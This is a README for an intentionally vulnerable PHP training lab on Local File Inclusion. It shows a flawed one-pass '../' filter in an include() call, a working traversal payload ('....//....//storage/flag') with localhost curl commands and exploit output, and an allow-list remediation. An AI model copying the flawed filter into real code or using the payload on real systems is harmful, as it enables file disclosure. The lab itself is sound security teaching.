# PHP Lab 02 — Local File Inclusion (LFI)

[![CI](https://github.com/issamdbg/php-lab-lfi/actions/workflows/ci.yml/badge.svg)](https://github.com/issamdbg/php-lab-lfi/actions/workflows/ci.yml)
![PHP](https://img.shields.io/badge/PHP-8.1%2B-777bb4?logo=php&logoColor=white)
![Docker](https://img.shields.io/badge/Docker-ready-2496ed?logo=docker&logoColor=white)
![License](https://img.shields.io/badge/license-MIT-green.svg)
![Intentionally vulnerable](https://img.shields.io/badge/status-intentionally%20vulnerable-critical)

> **Aegis Labs · Lab 02** — A deliberately vulnerable PHP application that teaches **Local File Inclusion (LFI)** through a realistic documentation portal, with **dynamic per-instance flags**, a guided challenge UI, an automated exploit, and a complete remediation guide.

> [!WARNING]
> **Educational use only.** This repository contains intentionally insecure code. Run it on `127.0.0.1` only — never deploy it to a public server, shared hosting, or an untrusted network.

---

## Table of contents

- [Why this lab](#why-this-lab)
- [The target: AtlasDocs](#the-target-atlasdocs)
- [Vulnerability at a glance](#vulnerability-at-a-glance)
- [Architecture](#architecture)
- [Quick start](#quick-start)
- [The challenge](#the-challenge)
- [Solution (spoilers)](#solution-spoilers)
- [Dynamic flags](#dynamic-flags)
- [Remediation](#remediation)
- [Testing & CI](#testing--ci)
- [Project structure](#project-structure)
- [Aegis Labs series](#aegis-labs-series)
- [Disclaimer](#disclaimer)
- [License](#license)

---

## Why this lab

Most PHP LFI tutorials stop at `?page=../../../../etc/passwd`. Real applications rarely make it that easy: developers add "sanitisation" that removes `../`, append file extensions, and move secrets outside the web root. This lab reproduces that gap between a naive filter and a real defence:

| Skill | What you practise |
|---|---|
| Source review | Trace user input from `$_GET['page']` to `include()` |
| Filter bypass | Understand why a single-pass `str_replace()` is defeated by `....//` |
| Exploitation | Recover a secret stored **outside** the document root |
| Impact | Explain how an LFI escalates (credential theft, RCE chains via log poisoning, source disclosure) |
| Remediation | Replace blacklists with allow-lists and `realpath()` confinement |

**Vulnerability class:** CWE-98 (PHP Local File Inclusion) / CWE-22 (Path Traversal)  
**Difficulty:** Easy · **Time:** 10–20 minutes · **Flag format:** `FLAG{lfi_<32 hex>}`

---

## The target: AtlasDocs

**AtlasDocs** is a small internal knowledge base with four documents (Overview, Getting started, Security, Changelog). Every article is a PHP template under `public/pages/` and the viewer selects one with the `page` query parameter:

```text
http://127.0.0.1:8082/index.php?page=getting-started
```

The operations team keeps a runtime secret — the lab flag — in `storage/flag.php`, **outside** the public web root. The application claims it cannot be requested directly. Your job is to prove otherwise by making the viewer include it.

---

## Vulnerability at a glance

`public/index.php`:

```php
$requested = (string) ($_GET['page'] ?? 'home');

// VULNERABLE: non-recursive blacklist + unconfined include()
$filtered = str_replace(['../', '..\\'], '', $requested);
$template = __DIR__ . '/pages/' . $filtered . '.php';

if (is_file($template)) {
    ob_start();
    include $template;
    $content = (string) ob_get_clean();
}
```

Three problems compound here:

1. **Blacklist instead of allow-list.** The code tries to strip dangerous sequences rather than permitting known page names.
2. **Non-recursive replacement.** `str_replace()` runs once. The input `....//` contains `../` starting at its third character; removing it leaves `../` again.
3. **No path confinement.** `realpath()` is never used to prove the resolved template stays inside `public/pages/`.

Because the flag file is a `.php` file that contains **no PHP tags**, `include` simply renders its content as plain text, wrapping it in the article layout.

---

## Architecture

```mermaid
flowchart LR
    A["Browser / curl"] -->|"GET /index.php?page=....//....//storage/flag"| B["public/index.php"]
    B --> C["str_replace('../', '', input) — one pass"]
    C --> D["include pages/{input}.php"]
    D --> E[("storage/flag.php<br/>outside web root")]
    E -->|"plain text rendered"| A
```

```text
public/                    ← web root (only this directory is served)
├── index.php              ← article viewer (vulnerable include)
├── submit.php             ← dynamic flag verification
├── pages/                 ← legitimate PHP templates
│   ├── home.php
│   ├── getting-started.php
│   ├── security.php
│   └── changelog.php
└── assets/lab.css

src/
├── bootstrap.php          ← constants + shared includes
├── Flag.php               ← dynamic flag generation / rotation / verification
└── layout.php             ← shared layout + mission panel

storage/                   ← runtime state, NOT web-accessible, git-ignored
└── flag.php               ← generated per instance: FLAG{lfi_<32 hex>}
```

---

## Quick start

### Option A — plain PHP (no Docker)

Requirements: **PHP 8.1+** (with built-in server) and **Python 3.9+** for the automated exploit script.

```bash
git clone https://github.com/issamdbg/php-lab-lfi.git
cd php-lab-lfi
./scripts/run.sh            # Linux / macOS
```

```powershell
git clone https://github.com/issamdbg/php-lab-lfi.git
cd php-lab-lfi
./scripts/run.ps1           # Windows PowerShell
```

Open <http://127.0.0.1:8082>. The first request generates `storage/flag.php` automatically.

### Option B — Docker Compose

```bash
docker compose up --build
# → http://127.0.0.1:8082
```

The compose file publishes the port on `127.0.0.1` only and stores runtime state in a named volume (`lab-storage`).

### Useful commands

| Task | Plain PHP | Docker |
|---|---|---|
| Start the lab | `./scripts/run.ps1` or `./scripts/run.sh` | `docker compose up --build` |
| Rotate the flag | `php scripts/reset.php` | `docker compose exec web php scripts/reset.php` |
| Run the exploit | `python3 solution/exploit.py --submit` | From the host: `python3 solution/exploit.py --submit` (port 8082 is published) |
| Run the E2E test | `python3 tests/e2e.py` | `docker build -t php-lab-lfi .` |

> If port `8082` is busy, set `LAB_PORT=9000` before running `run.ps1` / `run.sh`.

---

## The challenge

**Objective:** recover the per-instance flag stored in `storage/flag.php` and submit it on `/submit.php` (or the form at the bottom of the application).

The application loads documents like this:

```text
index.php?page=getting-started   →   public/pages/getting-started.php
```

The developer strips `../` once to prevent directory traversal. Your goal is to reach `storage/flag.php` from `public/pages/` despite that filter.

### Hints

<details>
<summary>Hint 1 — Follow the input</summary>

The `page` parameter is concatenated between `public/pages/` and `.php`, then passed to `include()`. The `.php` suffix is added for you, so you only need to reach `storage/flag` without its extension.

</details>

<details>
<summary>Hint 2 — Break the filter</summary>

`str_replace('../', '', $input)` runs only once. What does the string `....//` become after one pass removes the `../` in its middle?

</details>

<details>
<summary>Hint 3 — Count the directories</summary>

The include resolves relative to `public/pages/`. Climbing two levels reaches the application root, where `storage/flag.php` lives. The full payload value for `page` is `....//....//storage/flag`.

</details>

---

## Solution (spoilers)

<details>
<summary>Click to reveal the step-by-step solution</summary>

### 1. Confirm normal behaviour

```bash
curl "http://127.0.0.1:8082/index.php?page=getting-started"
```

### 2. Trace the filter

| Step | Value |
|---|---|
| User input | `....//....//storage/flag` |
| After `str_replace('../', '', …)` | `../../storage/flag` |
| Path built by PHP | `public/pages/../../storage/flag.php` |
| Normalised target | `storage/flag.php` (application root) |

Because the file exists, `is_file()` passes; because it contains no `<?php` tags, `include` outputs the flag as text inside the article card.

### 3. Exploit in a browser or with curl

```text
http://127.0.0.1:8082/index.php?page=....//....//storage/flag
```

```bash
curl -s "http://127.0.0.1:8082/index.php?page=....//....//storage/flag" | grep -o 'FLAG{lfi_[0-9a-f]\{32\}}'
# FLAG{lfi_<32 hex characters>}
```

### 4. Submit the flag

Open <http://127.0.0.1:8082/submit.php>, paste the flag, and verify — or let the automated exploit do it:

```bash
python3 solution/exploit.py --submit
```

```text
[*] Target  : http://127.0.0.1:8082
[*] Endpoint: /?page=....//....//storage/flag
[+] Flag recovered: FLAG{lfi_...}
[+] Submission : accepted
```

### 5. Prove the flag is dynamic

```bash
php scripts/reset.php
python3 solution/exploit.py --submit      # returns the new flag
```

The old flag is now rejected by `/submit.php`.

A full walkthrough — including alternative payloads, log analysis and escalation paths — is in [`docs/WRITEUP.md`](docs/WRITEUP.md).

</details>

---

## Dynamic flags

The flag is **never committed and never hardcoded**:

- `Flag::rotate()` creates `FLAG{lfi_<32 hex>}` from `random_bytes(16)`.
- It is stored in `storage/flag.php` outside the document root (mode `0640`), ignored by `.gitignore` and `.dockerignore`.
- Verification uses `hash_equals()` (constant-time comparison), so the submit endpoint cannot be used as a timing oracle.
- Each fresh clone, container, or `php scripts/reset.php` call produces a **new** flag. Sharing a flag from a writeup is useless.
- The E2E test rotates the flag mid-run and asserts that the exploit recovers the new value and that the previous value is rejected.

---

## Remediation

The fix is not "filter harder" — it is to stop treating user input as a file path:

```php
$pages = [
    'home'            => __DIR__ . '/pages/home.php',
    'getting-started' => __DIR__ . '/pages/getting-started.php',
    'security'        => __DIR__ . '/pages/security.php',
    'changelog'       => __DIR__ . '/pages/changelog.php',
];

$page = $pages[$_GET['page'] ?? 'home'] ?? null;
if ($page === null) {
    http_response_code(404);
    $content = 'Document not found';
} else {
    ob_start();
    include $page;          // path comes from a server-side allow-list
    $content = (string) ob_get_clean();
}
```

**Defence in depth**

- Keep secrets out of include paths entirely; never store them in files the template engine can load.
- If dynamic filenames are unavoidable, normalise with `realpath()` and verify the result starts with `realpath($pagesDir) . DIRECTORY_SEPARATOR`.
- Disable `allow_url_include` (and keep `allow_url_fopen` off unless required).
- Run PHP with `open_basedir` limited to the application directory and a non-root user.
- Log and alert on traversal sequences in request parameters.

See [`docs/REMEDIATION.md`](docs/REMEDIATION.md) for the full vulnerable-vs-fixed diff and regression test checklist.

---

## Testing & CI

The repository ships with a zero-dependency end-to-end test that starts the PHP built-in server on a free local port and verifies:

1. normal article rendering works;
2. `solution/exploit.py` recovers the current flag and `/submit.php` accepts it;
3. rotating the flag changes the value, the stale flag is rejected, and the exploit recovers the rotated flag.

```bash
python3 tests/e2e.py
# PASS  php-lab-lfi end-to-end  (flag1=FLAG{lfi_025655...  flag2=FLAG{lfi_32f717...)
```

GitHub Actions runs on every push and pull request:

- **PHP 8.3 & 8.4** — `php -l` across all sources + `tests/e2e.py`
- **Docker** — image build check

Run the same checks locally:

```bash
find . -name '*.php' -not -path './storage/*' -print0 | xargs -0 -n1 php -l
python3 tests/e2e.py
docker build -t php-lab-lfi .
```

---

## Project structure

```text
php-lab-lfi/
├── README.md                     ← this file
├── LICENSE                       ← MIT
├── Dockerfile / compose.yaml     ← container setup (127.0.0.1 only)
├── php.ini                       ← production-like runtime settings
├── public/                       ← web root
│   ├── index.php                 ← vulnerable viewer
│   ├── submit.php                ← flag verification
│   ├── pages/*.php               ← documentation templates
│   └── assets/lab.css            ← UI stylesheet (no external deps)
├── src/
│   ├── bootstrap.php             ← constants and includes
│   ├── Flag.php                  ← dynamic flag lifecycle
│   └── layout.php                ← shared layout and mission panel
├── storage/                      ← runtime state (git-ignored)
├── scripts/
│   ├── reset.php                 ← rotate the flag
│   ├── run.ps1 / run.sh          ← plain-PHP launchers
├── solution/exploit.py           ← automated PoC (stdlib only)
├── tests/e2e.py                  ← end-to-end test (stdlib only)
├── docs/
│   ├── WRITEUP.md                ← full offensive walkthrough
│   └── REMEDIATION.md            ← vulnerable vs fixed code
└── .github/workflows/ci.yml      ← lint, E2E, Docker build
```

---

## Aegis Labs series

| # | Lab | Repo | Focus |
|---|---|---|---|
| 01 | Remote File Inclusion | [`php-lab-rfi`](https://github.com/issamdbg/php-lab-rfi) | `allow_url_include`, attacker-hosted PHP |
| **02** | **Local File Inclusion** | **`php-lab-lfi`** (this repo) | Traversal, filter bypass, include to disclosure |
| 03 | SQL Injection | [`php-lab-sql-injection`](https://github.com/issamdbg/php-lab-sql-injection) | Auth bypass, UNION extraction |
| 04 | Session Hijacking | [`php-lab-session-hijack`](https://github.com/issamdbg/php-lab-session-hijack) | Predictable session IDs, cookie weaknesses |
| 05 | JWT (`alg:none`) | [`php-lab-jwt`](https://github.com/issamdbg/php-lab-jwt) | Hand-rolled JWT, signature bypass |

---

## Disclaimer

This project is provided **for education and authorised security testing only**. It is intentionally vulnerable. The author is not responsible for misuse, damage, or legal consequences resulting from running or adapting this code outside a controlled, local environment. Only test systems you own or have explicit written permission to test.

---

## License

[MIT](LICENSE) © 2026 ISSAM (issamdbg)
